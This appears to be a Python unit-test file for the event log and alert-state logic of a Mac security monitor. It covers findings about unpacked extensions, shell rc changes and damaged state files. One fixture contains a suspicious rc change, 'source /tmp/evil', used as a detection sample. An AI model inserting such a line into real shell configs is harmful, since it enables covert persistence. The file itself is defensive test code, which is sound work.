import contextlib
import hashlib
import io
import itertools
import json
import os
import subprocess
import sys
import tempfile
import time
import unittest
from datetime import datetime, timedelta
from pathlib import Path
from types import SimpleNamespace
from unittest import mock

ROOT = Path(__file__).resolve().parent.parent
LIB = ROOT / "src" / "lib"
sys.path.insert(0, str(LIB))

import events  # noqa: E402
import store as store_module  # noqa: E402
from events import digest_of, key_of, normalize, redact  # noqa: E402
from store import LockTimeout, Store  # noqa: E402

EVENT_FIELDS = ["id", "ts", "level", "section", "title", "detail", "action", "key", "state", "count", "until"]


def finding(level="alerta", section=6, code="unpacked_extension", subject="abc",
            title="Extensión sin empaquetar", detail="Carpeta /x/abc", action="Míralo"):
    return (level, str(section), code, subject, title, detail, action)


def encode(findings):
    return "".join(field + "\0" for item in findings for field in item).encode()


ALERT = finding()
ALERT_KEY = key_of(6, "unpacked_extension", "abc")
WARNING = finding("aviso", 10, "npm_age_missing", "npm", "Falta la edad mínima", "npm")
WARNING_KEY = key_of(10, "npm_age_missing", "npm")
CHANGE = finding("cambio", 4, "rc_changed", ".zshrc", "Cambió .zshrc", "+ alias a=b")
CHANGE_KEY = key_of(4, "rc_changed", ".zshrc")
LOST_KEY = key_of(0, "pending_lost", "open.json")
ALL = "1,2,4,6,10"
ENDED = "Ya no se ve, y nadie la revisó: "


class EventsCase(unittest.TestCase):
    def setUp(self):
        tmp = tempfile.TemporaryDirectory()
        self.addCleanup(tmp.cleanup)
        self.tmp = Path(tmp.name)
        self.use_folder("l'été dev")

    def use_folder(self, name):
        self.data = self.tmp / name
        Store(str(self.data)).write("baseline.txt", "")

    def run_events(self, *args, stdin=b"", code=0):
        result = subprocess.run(
            [sys.executable, "-I", "-B", str(LIB / "events.py"), str(self.data), *args],
            input=stdin, stdout=subprocess.PIPE, stderr=subprocess.PIPE, timeout=30,
        )
        self.assertEqual(result.returncode, code, result.stderr.decode())
        return result

    def reconcile(self, findings=(), sections=ALL, blocked="", full=False, fda=None, browser_watch=None, code=0):
        args = ["reconcile", "--sections", sections, "--blocked", blocked]
        args += ["--full"] if full else []
        args += ["--fda", fda] if fda else []
        args += ["--browser-watch", browser_watch] if browser_watch else []
        return self.run_events(*args, stdin=encode(findings), code=code)

    def run_inside(self, *args, stdin=b"", now=None):
        """En este mismo proceso, para poder cambiar la hora o los límites."""
        now = now or events.local_time()
        errors = io.StringIO()
        with mock.patch.object(events, "local_time", return_value=now), mock.patch.object(
            sys, "stdin", SimpleNamespace(buffer=io.BytesIO(stdin))
        ), contextlib.redirect_stderr(errors):
            return events.main([str(self.data), *args]), errors.getvalue()

    def open_file_not_saved(self):
        """Mientras dura, open.json se puede leer y no se puede escribir. Solo vale para `run_inside`."""
        real_write = Store.write

        def fail_on_open(store, name, text):
            if name == "open.json":
                raise PermissionError("open.json: no se puede escribir")
            real_write(store, name, text)

        return mock.patch.object(Store, "write", fail_on_open)

    def read_json(self, name):
        return json.loads((self.data / name).read_text())

    def open_json(self):
        return self.read_json("open.json")

    def status(self):
        return self.read_json("status.json")

    def log(self):
        return [json.loads(line) for line in (self.data / "events.jsonl").read_text().split("\n") if line]

    def logged(self, key):
        return [event for event in self.log() if event["key"] == key]

    def states(self):
        return [event["state"] for event in self.log()]

    def files(self):
        return {file.name: file.read_bytes() for file in self.data.iterdir()}


class ReconcileTest(EventsCase):
    def test_persistent_condition_logs_once(self):
        for _ in range(3):
            self.reconcile([ALERT])
        self.assertEqual(self.states(), ["open"])

    def test_disappearing_condition_logs_resolved(self):
        self.reconcile([WARNING])
        self.reconcile([])
        opened, resolved = self.log()
        self.assertEqual((opened["state"], resolved["state"]), ("open", "resolved"))
        self.assertEqual((resolved["key"], resolved["title"]), (WARNING_KEY, "Ya no está: " + opened["title"]))
        self.assertEqual(self.open_json(), {})
        self.assertEqual(self.status()["state"], "ok")

    def test_blocked_section_keeps_condition_open(self):
        self.reconcile([ALERT], sections="6")
        self.reconcile([], sections="6", blocked="6")
        self.assertIn(ALERT_KEY, self.open_json())
        self.assertEqual(self.states(), ["open"])

    def test_damaged_browser_file_keeps_the_alerts_of_its_section(self):
        damaged = finding("aviso", 6, "damaged_browser_file", "x/Preferences")
        warning = finding("aviso", 6, "powerful_extension", "abc")
        other = finding("alerta", 10, "x", "y")
        self.reconcile([ALERT, warning, other])
        self.run_events("review", key_of(10, "x", "y"))
        self.reconcile([damaged], full=True)
        self.assertEqual(set(self.open_json()), {ALERT_KEY, key_of(6, "damaged_browser_file", "x/Preferences")})
        self.assertEqual((self.status()["state"], self.status()["incomplete"]), ("alert", False))
        # Aceptarlo no cambia nada de eso: la alerta se cierra cuando el archivo ya no está dañado.
        self.run_events("accept", key_of(6, "damaged_browser_file", "x/Preferences"))
        self.reconcile([damaged], full=True)
        self.assertEqual(self.open_json()[ALERT_KEY]["state"], "open")
        self.reconcile([], full=True)
        self.assertEqual({key: entry["state"] for key, entry in self.open_json().items()}, {ALERT_KEY: "resolved"})

    def test_accepted_damaged_file_leaves_the_mac_clean(self):
        self.reconcile([finding("aviso", 6, "damaged_browser_file", "x")], sections=WHOLE, full=True)
        self.run_events("accept", key_of(6, "damaged_browser_file", "x"))
        self.reconcile([finding("aviso", 6, "damaged_browser_file", "x")], sections=WHOLE, full=True)
        self.assertEqual((self.status()["state"], self.status()["message"]), ("ok", "Todo limpio"))

    def test_unchecked_section_keeps_condition_open(self):
        self.reconcile([ALERT])
        self.reconcile([], sections="1,2,4")
        self.assertIn(ALERT_KEY, self.open_json())
        self.assertEqual(self.status()["state"], "alert")

    def test_every_event_has_all_fields(self):
        self.reconcile([ALERT, CHANGE])
        self.reconcile([])
        self.run_events("add", "info", "Hola", "", "")
        for key in (ALERT_KEY, CHANGE_KEY):
            self.run_events("review", key)
        self.reconcile([], full=True)
        log = self.log()
        self.assertEqual([event["level"] for event in log], ["alerta", "cambio", "alerta", *["info"] * 3, "limpio"])
        for event in log:
            self.assertEqual(list(event), EVENT_FIELDS)
            self.assertIsNotNone(datetime.fromisoformat(event["ts"]).tzinfo)
        self.assertEqual(log[0]["section"], 6)
        self.assertEqual((log[0]["count"], log[0]["until"], log[-1]["key"]), (None, None, None))

    def test_open_entry_has_event_and_review_data(self):
        self.reconcile([ALERT])
        entry = self.open_json()[ALERT_KEY]
        self.assertEqual(entry, {
            **self.log()[0], "code": "unpacked_extension", "reviewed": False,
            "digest": digest_of("alerta", ALERT[4], ALERT[5]),
        })

    def test_changed_content_logs_again_and_needs_review(self):
        self.reconcile([ALERT])
        self.run_events("review", ALERT_KEY)
        self.reconcile([finding(detail="Carpeta /x/otra")])
        self.assertEqual(self.states(), ["open", "point", "open"])
        entry = self.open_json()[ALERT_KEY]
        self.assertEqual((entry["detail"], entry["reviewed"]), ("Carpeta /x/otra", False))

    def test_pid_change_in_the_detail_is_not_a_change(self):
        self.reconcile([finding(detail="node pid 12 en 1.2.3.4:443")])
        self.reconcile([finding(detail="node pid 99 en 1.2.3.4:8080")])
        self.assertEqual(self.states(), ["open"])

    def test_same_key_keeps_the_most_severe(self):
        for findings in ([finding("aviso"), ALERT], [ALERT, finding("aviso")]):
            self.reconcile(findings)
        self.assertEqual([event["level"] for event in self.log()], ["alerta"])

    def test_same_key_and_level_shows_every_detail_in_any_order(self):
        one, two = finding(detail="proceso a"), finding(detail="proceso b")
        self.reconcile([one, two])
        self.reconcile([two, one, two])
        self.assertEqual(self.states(), ["open"])
        self.assertEqual(sorted(self.open_json()[ALERT_KEY]["detail"].split("\n")), ["proceso a", "proceso b"])

    def test_second_finding_with_a_reviewed_key_alerts(self):
        self.reconcile([ALERT])
        self.run_events("review", ALERT_KEY)
        self.reconcile([ALERT, finding(detail="Carpeta /x/nueva")])
        self.assertEqual(self.status()["state"], "alert")
        self.assertIn("/x/nueva", self.open_json()[ALERT_KEY]["detail"])

    def test_incomplete_input_keeps_the_rest_and_resolves_nothing(self):
        self.reconcile([ALERT, WARNING])
        complete, broken = encode([WARNING]), encode([finding(section="x")])
        shifted = b"suelto\0"
        for name, stdin in (
            ("cut in a field", complete + encode([ALERT])[:-5]),
            ("cut between fields", complete + b"alerta\0" + b"6\0"),
            ("invalid section", complete + broken),
            ("unknown level", complete + encode([finding("grave")])),
            ("shifted", shifted + complete),
        ):
            with self.subTest(name):
                result = self.run_events("reconcile", "--sections", ALL, "--full", stdin=stdin, code=3)
                self.assertEqual(len(result.stderr.decode().splitlines()), 1)
                self.assertEqual(set(self.open_json()), {ALERT_KEY, WARNING_KEY})
        self.assertEqual(self.states(), ["open", "open"])

    def test_oversized_input_resolves_nothing(self):
        self.reconcile([ALERT])
        with mock.patch.object(events, "MAX_INPUT", len(encode([WARNING]))):
            code, _ = self.run_inside("reconcile", "--sections", ALL, stdin=encode([WARNING, WARNING]))
        self.assertEqual(code, 3)
        self.assertEqual(set(self.open_json()), {ALERT_KEY, WARNING_KEY})

    def test_info_is_logged_once_and_never_counts(self):
        info = finding("info", 10, "firefox_uncovered", "firefox", "Firefox no se revisa", "x")
        for _ in range(2):
            self.reconcile([info], full=True)
        self.assertEqual([event["level"] for event in self.log()], ["info", "limpio"])
        status = self.status()
        self.assertEqual((status["state"], status["unreviewed"]), ("ok", 0))
        self.assertEqual(json.loads(self.run_events("pending").stdout), [])
        (entry,) = self.open_json().values()
        self.assertTrue(entry["reviewed"])  # la app avisa de todo lo que no esté revisado

    def test_test_alert_is_resolved_by_the_next_full_check(self):
        self.reconcile([finding(section=0, code="test")], sections="0")
        self.reconcile([])
        self.assertEqual(self.status()["state"], "alert")
        self.reconcile([], full=True)
        self.assertEqual(self.status()["state"], "ok")

    def test_unchanged_files_are_not_rewritten(self):
        def versions():
            files = [(self.data / name).stat() for name in ("open.json", "events.jsonl")]
            return [(file.st_ino, file.st_mtime_ns) for file in files]

        self.reconcile([ALERT, CHANGE])
        before = versions()
        self.reconcile([ALERT, CHANGE])
        self.reconcile([ALERT])
        self.assertEqual(versions(), before)


    def test_open_entry_is_refreshed_with_what_the_check_sees_now(self):
        now = events.local_time()
        args = ["reconcile", "--sections", ALL]
        self.run_inside(*args, stdin=encode([finding(detail="node pid 12")]), now=now - timedelta(minutes=5))
        self.run_events("review", ALERT_KEY)
        before = self.open_json()[ALERT_KEY]
        self.assertTrue(before["reviewed"])
        (self.data / "reviewed.json").unlink()  # lo que ya se revisó no vuelve a avisar por eso
        self.run_inside(*args, stdin=encode([finding(detail="node pid 99")]), now=now)
        self.assertEqual(self.open_json()[ALERT_KEY], {**before, "detail": "node pid 99"})
        self.assertEqual(self.states(), ["open", "point"])

    def test_edited_entry_gets_its_level_back(self):
        self.reconcile([ALERT])
        good = self.open_json()
        (self.data / "open.json").write_text(json.dumps({ALERT_KEY: {**good[ALERT_KEY], "level": "info"}}))
        self.reconcile([ALERT])
        self.assertEqual(self.open_json(), good)
        self.assertEqual(self.status()["state"], "alert")

    def test_full_check_of_nothing_is_not_a_check(self):
        for sections in ("0", ""):
            self.reconcile([], sections=sections, full=True)
            self.assertFalse((self.data / "events.jsonl").exists())
            self.assertEqual((self.status()["ts"], self.status()["full_ts"]), (None, None))


DAMAGES = ("symlink", "hardlink", "folder", "unreadable", "damaged")


class IncompleteTest(EventsCase):
    """Una revisión que no vio todo registra lo que puede y nunca dice «Todo limpio»."""

    def damage(self, name, how):
        file, victim = self.data / name, self.tmp / "victim"
        victim.write_text("{}")
        with contextlib.suppress(FileNotFoundError):
            file.unlink()
        if how == "symlink":
            os.symlink(victim, file)
        elif how == "hardlink":
            os.link(victim, file)
        elif how == "folder":
            file.mkdir()
        elif how != "missing":
            file.write_text("{" if how == "damaged" else "{}")
            file.chmod(0o000 if how == "unreadable" else 0o600)

    def damaged_after_a_clean_check(self, name, how):
        self.use_folder(f"{name} {how}")
        self.reconcile([], full=True)
        before = self.status()
        self.damage(name, how)
        return before

    def test_new_alert_is_recorded_whatever_happens_to_the_state_files(self):
        for name, how in itertools.product(("open.json", "reviewed.json", "status.json"), DAMAGES):
            with self.subTest(name=name, how=how):
                self.damaged_after_a_clean_check(name, how)
                result = self.reconcile([ALERT], code=3)
                self.assertEqual(len(result.stderr.decode().splitlines()), 1)
                self.assertEqual(len(self.logged(ALERT_KEY)), 1)
                if name != "open.json":
                    self.assertIn(ALERT_KEY, self.open_json())
                if name != "status.json":
                    self.assertEqual((self.status()["state"], self.status()["incomplete"]), ("alert", True))
                self.assertEqual((self.tmp / "victim").read_text(), "{}")

    def test_failed_check_never_looks_clean(self):
        failed = finding("info", 1, "check_failed", "check_network")
        self.reconcile([], full=True)
        for full in (False, True):
            self.reconcile([failed], blocked="1", full=full)
            status = self.status()
            self.assertEqual(
                (status["state"], status["message"]), ("change", "Una revisión quedó incompleta"))
        self.reconcile([])  # una rápida no vio las demás secciones
        self.assertEqual(self.status()["state"], "change")
        self.reconcile([], full=True)
        self.assertEqual(self.status()["state"], "ok")

    def test_damage_never_looks_clean(self):
        for name, how in itertools.product(("open.json", "reviewed.json"), DAMAGES):
            with self.subTest(name=name, how=how):
                before = self.damaged_after_a_clean_check(name, how)
                self.reconcile([], full=True, code=3)
                status = self.status()
                self.assertEqual((status["state"], status["incomplete"]), ("change", True))
                lost = name == "open.json"
                self.assertEqual(
                    status["message"], "1 cambio sin revisar" if lost else "Una revisión quedó incompleta")
                self.assertEqual((status["unreviewed"], status["full_ts"]), (int(lost), before["full_ts"]))
                self.assertEqual([event["count"] for event in self.logged(None)], [1])

    def test_repairable_damage_lasts_until_the_next_full_check(self):
        files = ("reviewed.json", "status.json")
        for name, how in itertools.product(files, ("unreadable", "damaged")):
            with self.subTest(name=name, how=how):
                self.damaged_after_a_clean_check(name, how)
                self.reconcile([], code=3)
                self.reconcile([])
                self.assertEqual(self.status()["state"], "change")
                self.reconcile([], full=True)
                self.assertEqual((self.status()["state"], self.status()["incomplete"]), ("ok", False))

    def test_lost_change_is_announced_until_reviewed(self):
        for how in ("damaged", "unreadable", "one entry"):
            with self.subTest(how):
                self.use_folder(how)
                self.reconcile([CHANGE])
                if how == "one entry":
                    entry = {**self.open_json()[CHANGE_KEY], "title": None}
                    (self.data / "open.json").write_text(json.dumps({CHANGE_KEY: entry}))
                else:
                    self.damage("open.json", how)
                self.reconcile([], sections="1,2,4", code=3)
                self.reconcile([], full=True)
                self.assertEqual((self.status()["state"], self.status()["incomplete"]), ("change", False))
                (entry,) = json.loads(self.run_events("pending").stdout)
                self.assertEqual((entry["key"], entry["code"], entry["level"]), (LOST_KEY, "pending_lost", "cambio"))
                self.assertIn("registro", entry["detail"])
                self.assertEqual([event["id"] for event in self.logged(LOST_KEY)], [entry["id"]])
                self.run_events("review", LOST_KEY, entry["digest"])
                self.reconcile([], full=True)
                self.assertEqual((self.status()["state"], self.open_json()), ("ok", {}))

    def test_lost_notice_does_not_pile_up(self):
        for how in ("symlink", "folder", "damaged"):
            with self.subTest(how):
                self.use_folder(how)
                for _ in range(3):
                    if how == "folder":
                        with contextlib.suppress(FileNotFoundError):
                            (self.data / "open.json").rmdir()
                    self.damage("open.json", how)
                    self.reconcile([], code=3)
                    self.assertEqual(self.status()["unreviewed"], 1)
                self.assertEqual(len(self.logged(LOST_KEY)), 1)

    def test_second_loss_keeps_the_stored_notice(self):
        self.damage("open.json", "damaged")
        self.reconcile([CHANGE], code=3)
        entries = self.open_json()
        (self.data / "open.json").write_text(json.dumps({**entries, CHANGE_KEY: None}))
        self.reconcile([], code=3)
        self.assertEqual(self.open_json(), {LOST_KEY: entries[LOST_KEY]})
        self.assertEqual(len(self.logged(LOST_KEY)), 1)

    def test_log_does_not_fill_up_while_open_and_status_are_unsafe(self):
        self.damage("open.json", "symlink")
        self.damage("status.json", "symlink")
        for _ in range(3):
            self.reconcile([ALERT], code=3)
        self.assertEqual(sorted(event["key"] for event in self.log()), sorted([ALERT_KEY, LOST_KEY]))

    def test_lost_notice_survives_when_the_link_is_removed(self):
        self.reconcile([CHANGE])
        self.damage("open.json", "symlink")
        self.reconcile([], code=3)
        (self.data / "open.json").unlink()
        for full, code in ((False, 3), (False, 0), (True, 0), (True, 0)):
            self.reconcile([], full=full, code=code)
            self.assertEqual(list(self.open_json()), [LOST_KEY])
            self.assertEqual(self.status()["state"], "change")
        self.assertEqual(len(self.logged(LOST_KEY)), 1)

    def test_new_damage_after_a_complete_check_is_logged_again(self):
        for times in (1, 2):
            self.damage("open.json", "damaged")
            self.reconcile([], code=3)
            self.assertEqual([event["level"] for event in self.logged(LOST_KEY)], (["cambio", "info"] * times)[:-1])
            self.run_events("review", LOST_KEY)
            self.reconcile([], full=True)
            self.assertEqual(self.status()["state"], "ok")

    def test_lost_alert_stays_red_until_a_person_reviews_it(self):
        """Si había terminado, una revisión completa no la vuelve a encontrar."""
        for how in (*DAMAGES, "missing"):
            with self.subTest(how):
                self.use_folder(how)
                self.reconcile([ALERT])
                self.damage("open.json", how)
                self.reconcile([], sections="1,2,4", code=3)
                self.assertEqual((self.status()["state"], self.status()["incomplete"]), ("alert", True))
                repaired = how in ("unreadable", "damaged", "missing")
                self.reconcile([], sections="1,2,4", code=0 if repaired else 3)
                self.assertEqual(self.status()["state"], "alert")
                if repaired:
                    self.reconcile([], full=True, blocked="6")
                    self.run_events("clear")
                    self.assertEqual(self.status()["state"], "alert")
                    self.reconcile([], full=True)
                    self.assertEqual((self.status()["state"], self.status()["incomplete"]), ("alert", False))
                    self.assertEqual(self.run_events("verdict", "0").stdout, b"alert\n")
                    self.run_events("review", LOST_KEY)
                    self.reconcile([], full=True)
                    self.assertEqual(self.run_events("verdict", "0").stdout, b"clean\n")

    def test_lost_notice_says_what_does_not_come_back(self):
        self.reconcile([ALERT])
        self.damage("open.json", "damaged")
        self.reconcile([], code=3)
        entry = self.open_json()[LOST_KEY]
        self.assertIn("una alerta", entry["title"])
        self.assertIn("que ya no se veía", entry["detail"])
        self.assertNotIn("vuelven solos", entry["detail"])
        self.assertEqual(entry["action"], (
            "Abre el registro y mira las últimas alertas y los últimos cambios. Si no reconoces alguno, haz lo que dice su "
            "«Qué hacer». Si los reconoces todos, marca este aviso como revisado."))

    def test_only_reviewing_the_lost_notice_turns_the_red_off(self):
        self.reconcile([ALERT])
        self.damage("open.json", "damaged")
        self.reconcile([WARNING], sections="1,2,4", code=3)
        for key, state in ((WARNING_KEY, "alert"), (LOST_KEY, "change")):
            self.run_events("review", key)
            self.assertEqual((self.status()["state"], self.status()["incomplete"]), (state, True))

    def test_reviewed_alert_turns_the_red_off_after_another_kind_of_incomplete_run(self):
        self.run_events("reconcile", "--sections", ALL, stdin=encode([ALERT]) + b"alerta\0", code=3)
        self.run_events("review", ALERT_KEY)
        self.assertEqual(self.status()["state"], "change")

    def test_cut_finding_is_never_clean(self):
        self.reconcile([], full=True)
        full_ts = self.status()["full_ts"]
        for stdin in (encode([ALERT])[:-5], encode([finding("grave")])):
            self.run_events("reconcile", "--sections", ALL, "--full", stdin=stdin, code=3)
            status = self.status()
            self.assertEqual((status["state"], status["incomplete"], status["full_ts"]), ("change", True, full_ts))
        self.assertEqual([event["count"] for event in self.log()], [1])

    def test_incomplete_does_not_lower_alert_or_setup(self):
        cut = encode([ALERT]) + b"alerta\0"
        self.run_events("reconcile", "--sections", ALL, stdin=cut, code=3)
        self.assertEqual(self.status()["state"], "alert")
        self.use_folder("setup")
        (self.data / "baseline.txt").unlink()
        self.run_events("reconcile", "--sections", ALL, stdin=b"alerta\0", code=3)
        self.assertEqual(self.status()["state"], "setup")

    def test_findings_are_logged_once_while_the_open_file_is_unsafe(self):
        def change(path):
            return finding("cambio", 4, "rc_changed", ".zshrc", "Cambió .zshrc", f"source /tmp/{path}")

        self.damage("open.json", "symlink")
        for number, path in enumerate(("b", "b", "evil", "evil")):
            self.reconcile([finding(detail=f"node pid {number}"), change(path)], code=3)
        self.reconcile([ALERT], code=3)
        self.assertEqual([event["detail"] for event in self.logged(ALERT_KEY)], ["node pid 0", ALERT[5]])
        self.assertEqual([event["detail"] for event in self.logged(CHANGE_KEY)], ["source /tmp/b", "source /tmp/evil"])

    def test_unusable_baseline_is_setup(self):
        for how in ("symlink", "folder", "unreadable"):
            with self.subTest(how):
                self.use_folder(how)
                self.damage("baseline.txt", how)
                self.reconcile([])
                self.assertEqual(self.status()["state"], "setup")

    def test_baseline_that_is_too_big_is_not_a_missing_one(self):
        (self.data / "baseline.txt").write_text("x" * (1024 * 1024 + 1))
        self.reconcile([], blocked="13")
        self.assertNotEqual(self.status()["state"], "setup")

    def test_texts_are_hidden_once_and_before_taking_the_turn(self):
        """Con textos hechos a propósito tarda segundos, y mientras tanto nadie más podría guardar."""
        texts = []

        def redact(text, cut=False):
            with Store(str(self.data)).lock(timeout=0):
                texts.append(text)
            return text

        found = [finding(title=f"Título {number}", detail=f"Detalle {number}", subject=number) for number in "123"]
        with mock.patch.object(events, "redact", redact):
            code, _ = self.run_inside("reconcile", "--sections", ALL, stdin=encode(found))
        self.assertEqual((code, len(self.open_json())), (0, 3))
        self.assertCountEqual(texts, [text for item in found for text in item[4:6]])

    def test_user_orders_change_nothing_while_the_open_file_is_damaged(self):
        self.reconcile([ALERT, WARNING, CHANGE])
        entries = self.open_json()
        (self.data / "open.json").write_text(json.dumps({**entries, CHANGE_KEY: None}))
        before = {file.name: file.read_bytes() for file in self.data.iterdir()}
        for args in (["review", ALERT_KEY], ["review", "x"], ["accept", WARNING_KEY], ["ack"], ["clear"]):
            with self.subTest(args):
                result = self.run_events(*args, code=3)
                self.assertEqual(len(result.stderr.decode().splitlines()), 1)
                self.assertEqual({file.name: file.read_bytes() for file in self.data.iterdir()}, before)
        self.assertEqual(len(json.loads(self.run_events("pending", code=3).stdout)), 2)
        self.reconcile([ALERT, WARNING], code=3)
        self.run_events("accept", WARNING_KEY)
        self.assertEqual(set(self.open_json()), {ALERT_KEY, WARNING_KEY, LOST_KEY})

    def test_user_orders_do_not_hide_that_the_open_file_is_gone(self):
        self.reconcile([CHANGE])
        (self.data / "open.json").unlink()
        self.run_events("ack", code=3)
        self.assertEqual(self.run_events("pending", code=3).stdout, b"[]\n")
        self.assertFalse((self.data / "open.json").exists())
        self.reconcile([], code=3)
        self.assertEqual(list(self.open_json()), [LOST_KEY])

    def test_open_file_that_can_be_read_but_not_saved(self):
        self.reconcile([ALERT])
        with self.open_file_not_saved():
            for _ in range(3):
                code, _ = self.run_inside(
                    "reconcile", "--sections", ALL, "--full", stdin=encode([finding(code="otra")]))
                self.assertEqual(code, 3)
            self.assertEqual([event["state"] for event in self.log()], ["open", "open", "resolved"])
            self.assertEqual(self.run_inside("reconcile", "--sections", ALL, "--full")[0], 3)
        self.assertNotIn("limpio", [event["level"] for event in self.log()])
        self.assertEqual(
            (self.status()["state"], self.status()["message"]), ("alert", "1 alerta sin revisar"))
        self.reconcile([], full=True)
        self.run_events("review", ALERT_KEY)
        self.assertEqual(self.status()["state"], "ok")

    def test_red_kept_by_an_incomplete_run_can_be_turned_off(self):
        self.reconcile([finding(section=0, code="test")], sections="0")
        self.damage("reviewed.json", "symlink")
        self.reconcile([], full=True, code=3)
        self.assertEqual((self.status()["state"], self.open_json()), ("alert", {}))
        self.assertEqual(self.status()["message"], "Falta confirmar si una alerta sigue abierta")
        self.run_events("ack", code=3)
        self.reconcile([], code=3)
        self.assertEqual(self.status()["state"], "change")

    def test_event_is_in_the_log_even_if_the_process_dies_while_saving(self):
        real_write = Store.write

        def die_on_open(store, name, text):
            if name == "open.json":
                raise KeyboardInterrupt
            real_write(store, name, text)

        with mock.patch.object(Store, "write", die_on_open), self.assertRaises(KeyboardInterrupt):
            self.run_inside("reconcile", "--sections", ALL, stdin=encode([ALERT]))
        self.assertEqual(len(self.logged(ALERT_KEY)), 1)


EVERY = list(range(1, 14))
WHOLE = ",".join(map(str, EVERY))


class UncheckedTest(EventsCase):
    """`unchecked`: lo que no se pudo mirar la última vez que tocaba. Sin él, la app daría por bueno lo de antes."""

    def check(self, blocked="", code=0, **options):
        self.reconcile(sections=WHOLE, blocked=blocked, full=True, code=code, **options)
        return self.status()["unchecked"]

    def quick(self, blocked="", code=0):
        self.reconcile(sections="1,2,4", blocked=blocked, code=code)
        return self.status()["unchecked"]

    def set_old(self, value):
        (self.data / "status.json").write_text(json.dumps({**self.status(), "unchecked": value}))

    def test_a_full_check_says_which_sections_it_could_not_look_at(self):
        self.assertEqual(self.check(), [])
        self.assertEqual(self.check(blocked="12,6,6"), [6, 12])
        self.assertEqual(self.check(findings=[ALERT, WARNING], blocked="9"), [9])
        self.assertEqual(self.check(), [])

    def test_a_quick_check_only_speaks_of_its_sections(self):
        self.check(blocked="9")
        self.assertEqual(self.quick(blocked="2"), [2, 9])
        self.assertEqual(self.quick(), [9])
        self.assertEqual(self.check(), [])

    def test_findings_that_were_not_understood_leave_every_section_of_that_check(self):
        for sections, unchecked in (("1,2,4", [1, 2, 4]), (WHOLE, EVERY)):
            for stdin in (encode([ALERT])[:-5], encode([finding("grave")])):
                with self.subTest(sections=sections, stdin=stdin):
                    self.assertEqual(self.check(), [])
                    self.run_events("reconcile", "--sections", sections, stdin=stdin, code=3)
                    self.assertEqual(self.status()["unchecked"], unchecked)
        self.assertEqual(self.check(), [])
        with mock.patch.object(events, "MAX_INPUT", 10):
            self.run_inside("reconcile", "--sections", "9,10", stdin=encode([ALERT]))
        self.assertEqual(self.status()["unchecked"], [9, 10])

    def test_a_file_that_was_not_saved_leaves_every_section_of_that_check(self):
        real_write, real_append = Store.write, Store.append
        for name in ("open.json", "reviewed.json", "events.jsonl"):
            def fail(real):
                def save(store, file, text):
                    if file == name:
                        raise PermissionError(f"{file}: no se puede escribir")
                    real(store, file, text)
                return save

            with self.subTest(name):
                self.use_folder(name)
                self.assertEqual(self.check(), [])
                if name == "reviewed.json":
                    (self.data / name).unlink()  # si no cambia, no se escribe
                with mock.patch.object(Store, "write", fail(real_write)), mock.patch.object(
                    Store, "append", fail(real_append)
                ):
                    code, _ = self.run_inside("reconcile", "--sections", "2,9", stdin=encode([ALERT]))
                self.assertEqual((code, self.status()["unchecked"]), (3, [2, 9]))
                self.assertEqual(self.check(), [])

    def test_a_file_that_was_not_read_leaves_every_section_of_that_check(self):
        self.assertEqual(self.check(), [])
        (self.data / "reviewed.json").write_text("{")
        self.assertEqual(self.quick(code=3), [1, 2, 4])
        self.assertEqual(self.quick(), [])
        (self.data / "reviewed.json").write_text("{")
        self.assertEqual(self.check(code=3), EVERY)
        self.assertEqual(self.check(), [])
        (self.data / "status.json").write_text("{")
        self.assertEqual(self.quick(code=3), EVERY)

    def test_a_lost_list_leaves_every_section(self):
        """Con open.json se pierde lo que encontraron las demás secciones: sin esto, la app diría que está puesto."""
        path = self.data / "open.json"
        rest = [3, *range(5, 14)]
        damaged = {"dañada": "{", "con una parte dañada": json.dumps({WARNING_KEY: {}})}
        for name, text in damaged.items():
            with self.subTest(name):
                self.assertEqual(self.check(findings=[WARNING]), [])
                path.write_text(text)
                self.assertEqual(self.quick(code=3), EVERY)
                self.assertEqual(self.quick(), rest)
                self.assertEqual(self.check(), [])
        for reviewed in (False, True):  # si todo estaba revisado, que falte no es un problema que se avise
            with self.subTest("borrada", reviewed=reviewed):
                self.use_folder(f"borrada-{reviewed}")
                path = self.data / "open.json"
                self.assertEqual(self.check(findings=[WARNING]), [])
                if reviewed:
                    self.run_events("review", WARNING_KEY)
                path.unlink()
                self.assertEqual(self.quick(code=0 if reviewed else 3), rest if reviewed else EVERY)
                self.assertEqual(self.quick(), rest)
                self.assertEqual(self.check(), [])
        for order in ("ack", "clear"):  # ack la vuelve a escribir, vacía
            with self.subTest(order):
                self.use_folder(order)
                self.assertEqual(self.check(), [])
                (self.data / "open.json").unlink()
                self.run_events(order)
                self.assertEqual(self.status()["unchecked"], EVERY)

    def test_an_old_value_that_is_not_understood_counts_as_every_section(self):
        self.assertEqual(self.quick(), [3, *range(5, 14)], "la primera vez")
        for value in (None, "9", 9, {"9": 9}, True, [0], [14], [-1], [True], [9.0], ["9"], [[9]], [None], [9, "x"],
                      [10 ** 30]):
            with self.subTest(value=value):
                self.set_old(value)
                self.assertEqual(self.quick(), [3, *range(5, 14)])
        status = self.status()
        del status["unchecked"]  # la de la versión anterior
        (self.data / "status.json").write_text(json.dumps(status))
        self.assertEqual(self.quick(), [3, *range(5, 14)])
        self.set_old([12, 9, 12, 1])
        self.assertEqual(self.quick(), [9, 12])

    def test_the_test_alert_checks_nothing(self):
        test = [finding(section=0, code="test")]
        self.check(blocked="9")
        self.reconcile(test, sections="0")
        self.assertEqual(self.status()["unchecked"], [9])
        (self.data / "reviewed.json").write_text("{")
        self.reconcile(test, sections="0", code=3)
        self.assertEqual(self.status()["unchecked"], [9])
        self.set_old("x")
        self.reconcile(test, sections="0")
        self.assertEqual(self.status()["unchecked"], EVERY)

    def test_orders_of_a_person_keep_it(self):
        self.check(findings=[ALERT, WARNING, CHANGE], blocked="2,9")
        for args in (["review", ALERT_KEY], ["accept", WARNING_KEY], ["ack"], ["clear"], ["add", "info", "Hola", "", ""]):
            with self.subTest(args):
                self.run_events(*args)
                self.assertEqual(self.status()["unchecked"], [2, 9])
        self.set_old("x")
        self.run_events("clear")
        self.assertEqual(self.status()["unchecked"], EVERY)

    def test_it_only_changes_the_message_of_the_status(self):
        self.check()
        clean = self.status()
        self.assertEqual((clean["state"], clean["message"], clean["incomplete"]), ("ok", "Todo limpio", False))
        self.set_old(EVERY)
        self.run_events("clear")
        self.assertEqual({**self.status(), "unchecked": []}, {**clean, "message": UNSEEN})

    def test_browser_sections_are_not_unchecked_when_their_watch_is_off(self):
        self.assertEqual(self.check(browser_watch="off"), [])
        self.assertEqual(self.check(blocked="9"), [9])
        self.assertEqual(self.check(blocked="9,12", browser_watch="off"), [9])
        self.set_old([2, 5, 6, 7, 12, 13])
